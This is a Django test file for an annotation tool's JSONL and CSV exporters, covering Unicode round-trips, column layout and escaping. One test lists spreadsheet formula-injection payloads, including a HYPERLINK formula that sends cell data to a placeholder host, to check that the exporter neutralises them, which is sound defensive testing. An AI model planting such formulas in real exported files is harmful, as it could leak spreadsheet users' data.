"""P3-3a: the JSONL and CSV writers of normalised rows (design spec B.10)."""

import copy
import csv
import io
import json
import os
import tempfile

from django.test import SimpleTestCase

from projects.annotation_schema.spec import canonical_dict, parse_schema
from projects.custom_export import csv_columns, write_csv, write_jsonl

from .test_pipeline_results import FORM, schema

#: Bengali with a conjunct and a joiner, emoji (one with a joiner), Chakma, Kokborok in Latin script
AWKWARD = (
    'ক্ষ র‍্যাব বাংলা 🙂 👨‍👩‍👧 \U00011107\U00011127 Kókborok\r\nnext\tline, "quoted"'
)


def row(**changes):
    values = {
        "record_id": 812,
        "external_id": "urn:uuid:1",
        "project_id": 9,
        "schema_version": 3,
        "task_id": 4411,
        "stage": "super_checked",
        "language": "Bengali",
        "fields": {"text": AWKWARD, "translation": "অনুবাদ", "url": None},
        "answers": {
            "decision": "drop",
            "reasons": ["spam", "adult"],
            "quality": 2,
            "fluency": None,
            "count": -2.5,
            "whole": 0,
            "note": AWKWARD,
            "corrected": None,
            "marks": [{"start": 0, "end": 3, "text": "ক্ষ", "labels": ["person"]}],
            "errors": None,
        },
        "source": {"kind": "hf", "repo_id": "a/b", "row_index": 7},
        "annotated_by": 5,
        "reviewed_by": 6,
        "super_checked_by": None,
    }
    values.update(changes)
    return values


def as_csv(rows, form=None):
    out = io.StringIO(newline="")
    write_csv(rows, out, form or schema())
    return list(csv.reader(io.StringIO(out.getvalue(), newline="")))


def cells(one_row, form=None):
    header, values = as_csv([one_row], form)
    return dict(zip(header, values))


class JsonlTests(SimpleTestCase):
    def test_one_line_a_row_and_the_values_come_back(self):
        rows = [row(), row(record_id=813, answers={"decision": None})]
        out = io.StringIO()
        self.assertEqual(write_jsonl(iter(rows), out), 2)
        text = out.getvalue()
        self.assertTrue(text.endswith("\n"))
        lines = text[:-1].split("\n")
        self.assertEqual([json.loads(line) for line in lines], rows)
        self.assertEqual(list(json.loads(lines[0])), list(rows[0]), "key order")
        self.assertIn("বাংলা 🙂", lines[0], "written as text, not as escapes")

    def test_bengali_and_emoji_round_trip_through_a_utf8_file(self):
        with tempfile.TemporaryDirectory() as directory:
            path = os.path.join(directory, "rows.jsonl")
            with open(path, "w", encoding="utf-8") as out:
                write_jsonl([row()], out)
            with open(path, encoding="utf-8") as src:
                (line,) = list(src)
        self.assertEqual(json.loads(line), row())

    def test_no_character_that_some_readers_take_for_a_line_end_is_written(self):
        value = "a\u2028b\u2029c\x85d\ne"
        out = io.StringIO()
        write_jsonl([{"text": value}], out)
        self.assertEqual(len(out.getvalue().splitlines()), 1)
        self.assertEqual(json.loads(out.getvalue())["text"], value)

    def test_no_rows_is_an_empty_file(self):
        out = io.StringIO()
        self.assertEqual(write_jsonl([], out), 0)
        self.assertEqual(out.getvalue(), "")


class CsvTests(SimpleTestCase):
    def test_one_column_per_field_and_per_question(self):
        self.assertEqual(
            csv_columns(schema()),
            [
                "record_id",
                "external_id",
                "project_id",
                "schema_version",
                "task_id",
                "stage",
                "language",
                "fields.text",
                "fields.translation",
                "fields.url",
                # the fields with span questions
                "shown_fields.text",
                "shown_fields.translation",
                "answers.decision",
                "answers.reasons",
                "answers.quality",
                "answers.fluency",
                "answers.count",
                "answers.whole",
                "answers.note",
                "answers.corrected",
                "answers.marks",
                "answers.errors",
                "annotated_by",
                "reviewed_by",
                "super_checked_by",
                "source",
            ],
        )

    def test_a_form_without_span_questions_has_no_shown_columns(self):
        data = copy.deepcopy(FORM)
        data["questions"] = data["questions"][:1]
        columns = csv_columns(parse_schema(data))
        self.assertFalse([c for c in columns if c.startswith("shown_fields.")])

    def test_a_field_and_a_question_may_share_a_name_with_a_column(self):
        data = copy.deepcopy(FORM)
        data["fields"][2]["name"] = "language"
        data["questions"][2]["name"] = "language"
        columns = csv_columns(parse_schema(data))
        self.assertEqual(len(columns), len(set(columns)))

    def test_a_retired_question_keeps_its_column(self):
        data = canonical_dict(schema())
        data["questions"][6]["retired"] = True
        form = parse_schema(data, server_managed=True)
        self.assertEqual(cells(row(), form)["answers.note"], AWKWARD)

    def test_the_cells(self):
        got = cells(row())
        self.assertEqual(got["record_id"], "812")
        self.assertEqual(got["answers.reasons"], "spam;adult")
        self.assertEqual(got["answers.quality"], "2")
        self.assertEqual(got["answers.count"], "-2.5", "a number is not escaped")
        self.assertEqual(got["answers.whole"], "0")
        self.assertEqual(json.loads(got["answers.marks"]), row()["answers"]["marks"])
        self.assertIn("ক্ষ", got["answers.marks"])
        self.assertEqual(json.loads(got["source"]), row()["source"])
        for empty in (
            "fields.url",
            "shown_fields.text",
            "answers.fluency",
            "answers.corrected",
            "answers.errors",
            "super_checked_by",
        ):
            self.assertEqual(got[empty], "", empty)

    def test_bengali_and_emoji_round_trip(self):
        with tempfile.TemporaryDirectory() as directory:
            path = os.path.join(directory, "rows.csv")
            with open(path, "w", encoding="utf-8", newline="") as out:
                self.assertEqual(write_csv(iter([row()]), out, schema()), 1)
            with open(path, encoding="utf-8", newline="") as src:
                header, values = list(csv.reader(src))
        got = dict(zip(header, values))
        self.assertEqual(got["fields.text"], AWKWARD)
        self.assertEqual(got["answers.note"], AWKWARD)

    def test_the_shown_text_of_a_span_field(self):
        got = cells(row(shown_fields={"text": "<ls-stub></ls-stub>"}))
        self.assertEqual(got["shown_fields.text"], "<ls-stub></ls-stub>")
        self.assertEqual(got["shown_fields.translation"], "")

    def test_values_that_are_not_text_are_json(self):
        got = cells(row(fields={"text": True, "translation": [1, "ব"], "url": 3}))
        self.assertEqual(got["fields.text"], "true")
        self.assertEqual(got["fields.translation"], '[1,"ব"]')
        self.assertEqual(got["fields.url"], "3")

    def test_formulas_are_escaped(self):
        attack = '=HYPERLINK("http://x.invalid/?v="&A1,"click")'
        for payload in (attack, "+1+1", "-2+3", "@SUM(A1)", "\tx", "\r=1"):
            got = cells(
                row(
                    external_id=payload,
                    fields={"text": payload, "translation": None, "url": None},
                    shown_fields={"text": payload},
                    answers={"note": payload, "decision": payload},
                )
            )
            for column in (
                "external_id",
                "fields.text",
                "shown_fields.text",
                "answers.note",
                "answers.decision",
            ):
                self.assertEqual(got[column], "'" + payload, column)
        # a plain number stored as text is left alone
        self.assertEqual(cells(row(external_id="-3"))["external_id"], "-3")

    def test_only_the_declared_columns_are_written(self):
        out = io.StringIO()
        write_csv([row(annotator_email="a@b.invalid")], out, schema())
        self.assertNotIn("a@b.invalid", out.getvalue())

    def test_no_rows_is_the_header(self):
        self.assertEqual(as_csv([]), [csv_columns(schema())])

    def test_a_row_without_the_optional_keys(self):
        bare = {"record_id": 1, "fields": {}, "answers": {}}
        got = cells(bare)
        self.assertEqual(got["record_id"], "1")
        self.assertEqual([v for k, v in got.items() if k != "record_id" and v], [])
